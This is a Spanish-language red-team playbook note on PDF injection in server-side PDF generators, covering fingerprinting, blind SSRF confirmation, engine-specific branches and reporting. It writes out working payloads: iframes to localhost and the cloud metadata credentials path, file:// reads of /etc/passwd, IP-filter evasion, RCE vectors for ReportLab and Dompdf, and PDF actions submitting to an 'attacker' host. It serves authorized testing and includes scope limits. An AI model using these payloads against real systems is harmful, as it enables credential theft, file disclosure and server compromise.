---
tags:
  - Web/Red-Team
  - PDF-Injection
  - Pentesting/Explotacion
  - Tipo/Playbook
Descripción: "El procedimiento completo: fingerprint antes que payload, SSRF ciega como primera confirmación y la rama propia de cada motor"
Fecha de actualización: 2026-12-29
Nota previa: "[[06 - Detección y telemetría de PDF Injection]]"
Nota siguiente: ""
Area: "[[PDF Injection.base|PDF Injection]]"
---

Las notas anteriores explican cada técnica. Esta es la capa que falta: <mark style="background: #ADCCFFA6;">qué hacer, en qué orden, y qué rama tomar según el motor</mark>. Para tenerla abierta durante un engagement.

Dos reglas gobiernan el sub-tema: <mark style="background: #FF5582A6;">**el `exiftool` va antes que el primer `payload`**</mark> —la mitad de los motores no ejecutan JavaScript y el repertorio cambia entero—, y **el PDF tiene más superficie que la página** —adjuntos, metadatos y anotaciones incluidos—.

# El flujo

```mermaid
flowchart TD
    A["La app genera un PDF<br>con datos míos"] --> B["1 · exiftool sobre un<br>PDF de muestra"]
    B --> C["2 · &lt;b&gt;test&lt;/b&gt;"]
    C --> D{"¿se interpreta?"}
    D -->|"No"| Z["Probar otros campos;<br>si ninguno → clase B"]
    D -->|"Sí"| E["3 · &lt;img src=COLLAB&gt;<br>SSRF ciega → ya es reportable"]
    E --> F{"¿qué motor<br>dijo exiftool?"}
    F -->|"Chromium / WebKit"| G["4a · Vía navegador"]
    F -->|"Renderizador propio"| H["4b · Vector del motor"]
    F -->|"PDF-Lib / jsPDF"| I["4c · Clase B:<br>inyectar ')'"]
    G --> G1["script → window.location"]
    G1 --> G2["iframe a 127.0.0.1<br>y a 169.254.169.254"]
    G2 --> G3["LFI: XHR file:// + btoa<br>o redirector"]
    H --> H1["ReportLab → pickle<br>Dompdf → @font-face<br>WeasyPrint → attachment<br>Browsershot → UNC"]
    I --> I1["qpdf: ¿( sin escapar?"]
    I1 --> I2["/SubmitForm o /JS<br>+ probar en Chrome"]
    G3 --> R["5 · Reporte"]
    H1 --> R
    I2 --> R
```

# Señales

Lo que devuelve el PDF —o lo que no devuelve— traducido. <mark style="background: #ADCCFFA6;">Aquí la señal casi nunca está en la respuesta HTTP: está en el fichero, en una petición OOB o en un adjunto</mark>.

| Lo que ves | Qué significa | A dónde va |
| - | - | - |
| Sale `<b>negrita</b>` **literal** en el PDF | <mark style="background: #FF5582A6;">no hay inyección</mark>, o se escapa a entidades | queda la clase B: inyección en el formato PDF, no en el HTML |
| Sale en **negrita** | HTML injection confirmada | sigue al escalón 2, no saltes a JS |
| Llega la petición a tu Collaborator | <mark style="background: #FFB86CA6;">SSRF confirmada</mark>: ya es reportable aunque no haya nada más | es el escalón que **no se salta** |
| Aparece la `x` del `document.write` | el motor **es un navegador** | rama 4a, techo máximo |
| Negrita sí, `<script>` no | renderizador propio (WeasyPrint, mPDF, TCPDF, Dompdf) | rama 4b: vector específico del motor |
| `document.write(window.location)` imprime `file:///.../tmp_wkhtmlto_pdf_XXXX.html` | tres cosas a la vez: el JS corre **en el servidor**, la ruta de trabajo del generador, y el motor exacto por el nombre del temporal | <mark style="background: #8000E1A6;">es el punto de partida del LFI</mark> |
| `exiftool` da `Creator: wkhtmltopdf` / `Producer: Qt` / `Skia/PDF` | motor de navegador | rama 4a |
| `exiftool` da `dompdf` · `ReportLab` · `WeasyPrint` · `mPDF` · `TCPDF` | renderizador propio, **sin JavaScript** | rama 4b, y el CVE del motor |
| `exiftool` no da nada reconocible | deduce por el `User-Agent` de la SSRF, por `qpdf` o por el soporte de `@page` | paso 1 igualmente |
| `CreateDate` muy posterior a tu petición | el PDF se genera **en diferido** | explica por qué «no funciona» lo que sí funcionó: miras el sitio equivocado |
| No ves nada al instante | *worker* asíncrono, o el PDF llega por correo | <mark style="background: #FFB8EBA6;">el fallo no es el payload</mark>: espera y busca el canal de entrega |
| `pdfdetach -list` lista un fichero embebido | el LFI **funcionó** | va en el checklist fijo: si no lo corres, das por fallido un LFI que entró |
| El contenido extraído sale corrupto | el PDF corrompe binario | codifica con `btoa()` y trocea |

> [!danger]+ Sin control, no hay oráculo
> Dos controles baratos antes de concluir nada. **Uno**: mete `<b>negrita</b>` y un texto plano de control en el mismo campo — si ninguno de los dos aparece, el campo no llega al PDF y no estás probando lo que crees. **Dos**: <mark style="background: #FF5582A6;">confirma siempre el vector, no lo deduzcas de la versión</mark>. Reportar un CVE por número de versión sin PoC es la forma más rápida de que te lo cierren como no reproducible.

# 1 · Fingerprint, antes de nada

```shell-session
$ exiftool -Creator -Producer -CreateDate invoice.pdf
```

| Firma | Rama |
| - | - |
| `Chromium` / `Skia/PDF` · `wkhtmltopdf` / `Qt` | 4a — navegador, techo máximo |
| `dompdf` · `WeasyPrint` · `ReportLab` · `mPDF` · `TCPDF` | 4b — vector propio, <mark style="background: #FF5582A6;">sin JavaScript</mark> |
| Nada reconocible | Deducir por `User-Agent` de la SSRF, `qpdf`, o soporte de `@page` |

El `CreateDate` frente a la hora de tu petición te dice si el PDF se genera en diferido — lo que explica por qué a veces "no funciona" lo que sí funcionó.

# 2-3 · Confirmar, de silencioso a ruidoso

```html
<b>test</b>                        ← silencioso. ¿se interpreta el HTML?
<img src="https://ID.oast.fun/a">  ← ruidoso, pero YA ES REPORTABLE
<script>document.write('x')</script>  ← ¿es un navegador?
```

<mark style="background: #8000E1A6;">Para cuando llegue la petición al Collaborator ya tienes un hallazgo entregable</mark>, con independencia de que la escalada funcione. Entrégalo antes de seguir: un *scope change* o un parche a mitad del engagement no te quita lo ya confirmado.

Si ningún campo refleja HTML, no abandones: pasa a la **clase B** (paso 4c). Que no acepte HTML no quiere decir que escape los paréntesis.

# 4a · Rama navegador

```html
<script>document.write(window.location)</script>          → la ruta de trabajo
<iframe src="http://127.0.0.1:8080/" width=800 height=500> → SSRF completa
<iframe src="http://169.254.169.254/latest/meta-data/">    → metadatos cloud
<iframe src="file:///etc/passwd" width=800 height=500>     → LFI directo
```

Si `file://` sale vacío, el **redirector** (`header("Location: file://...")`) lo desbloquea: la validación ocurre antes de la primera petición, no en la redirección.

Etiquetas alternativas si `<iframe>`/`<img>` están filtradas: `<input type=image src>`, `<video src>`, `<svg><image href>`, `<embed src>`, `<object data>`, `<base href>`.

Evasión de filtros de IP interna: `[2002:a9fe:a9fe::]` (6to4), `[64:ff9b::a9fe:a9fe]` (NAT64).

# 4b · Rama motor propio

| Motor | Primer intento |
| - | - |
| **ReportLab** | `<onDraw name="..." label="..."/>` → RCE por `pickle` (< 4.4.8) |
| **Dompdf** | versión ≤ 1.2.1 → `@font-face{src:url(http://a/x.php)}` → RCE |
| **WeasyPrint** | `<link rel="attachment" href="file:///etc/passwd">` → `pdfdetach -saveall` |
| **Browsershot** | `\\localhost\etc\passwd` (UNC) → LFI |
| **TCPDF** | `<img src="/noexiste">` → fuga de rutas; bypass `&#102;ile:` y `..%2f` |
| **mPDF** | ruta a un directorio → *warning* con enumeración de FS |

<mark style="background: #FF5582A6;">Confirma el RCE con un `id` o una petición saliente y para ahí.</mark> Y **no** lances el *billion laughs* ni el oráculo de `@font-face` contra producción: son ataques de disponibilidad ([[06 - Detección y telemetría de PDF Injection|telemetría]]).

# 4c · Rama clase B

```text
Entrada: Samuel)
$ qpdf --qdf --object-streams=disable out.pdf - | grep -n "Samuel"
  (Samuel\))  → escapado, no inyectable
  (Samuel))   → inyectable
```

```text
/blah)>>/A<</S/SubmitForm/F(https://attacker/)/Flags 256>>/>>(
/blah)>>/A<</S/JavaScript/JS(app.alert(1);)/Type/Action>>/>>(
```

<mark style="background: #FFB86CA6;">Prueba en Chrome, no solo en Acrobat</mark>, y busca el escenario que da impacto: inyectar en el PDF **que recibe otro usuario**.

# 5 · Reporte

| Pieza | Por qué el triaje la pide |
| - | - |
| El PDF generado + el campo y el valor inyectado | Reproducibilidad |
| **Motor y versión** (`exiftool`) | Fija la severidad y la corrección concreta |
| Log del Collaborator con marca de tiempo e IP | Prueba la SSRF sin necesidad de pivotar |
| **Qué lector hace falta** (clase B) | Un PoC que solo va en Acrobat con otra severidad |
| Lo mínimo para probar el impacto | Metadatos cloud: la primera línea, no el rol entero |
| Corrección | <mark style="background: #FF5582A6;">`network_mode: none` + escapar entidades</mark>, en ese orden |
| Los valores que dejaste persistidos | Para que el cliente los limpie de su base de datos |

> [!danger]+ Los tres límites de alcance
> - **Credenciales cloud**: un `iframe` a `169.254.169.254/latest/meta-data/iam/security-credentials/` devuelve claves válidas. Demuestra el acceso con la ruta base y **no uses las claves**.
> - **RCE**: confirma con `id` y para. Nada de web shells ni persistencia.
> - **Agotamiento de recursos**: *billion laughs* y el oráculo de `@font-face` son DoS. Solo en la réplica local.

# Criterio de abandono

- Ningún campo refleja HTML **y** los paréntesis salen escapados en `qpdf` → entrada saneada; no hay bug.
- Hay reflejo de HTML pero cero salida de red y cero `file://` → el renderizador está aislado. <mark style="background: #8000E1A6;">Reporta la inyección como vector con impacto limitado</mark>: es un hallazgo honesto y el aislamiento puede caer en otro despliegue.
- El motor es un renderizador propio actualizado y su vector específico no aplica → documenta el fingerprint y cierra.
- El PDF nunca llega (cola rota, entrega por correo que no controlas) → revisa el Collaborator igualmente: la petición puede haber llegado aunque el fichero no.

> [!info]+ Notas que sostienen cada paso
> [[00 - Introducción a HTML injection en generadores de PDF|00 · las dos clases y el panorama de motores]] · [[01 - Detección y fingerprinting de generadores de PDF|01 · firmas de metadatos]] · [[02 - Explotación de la generación de PDF|02 · cadena genérica y vectores por motor]] · [[03 - Inyección en el formato PDF|03 · clase B, la que casi nadie prueba]] · [[04 - Arsenal de herramientas para PDF Injection|04 · exiftool, qpdf, pdfdetach, laboratorio]] · [[05 - Prevención de la generación de PDF|05 · aislamiento y configuración]] · [[06 - Detección y telemetría de PDF Injection|06 · telemetría]].
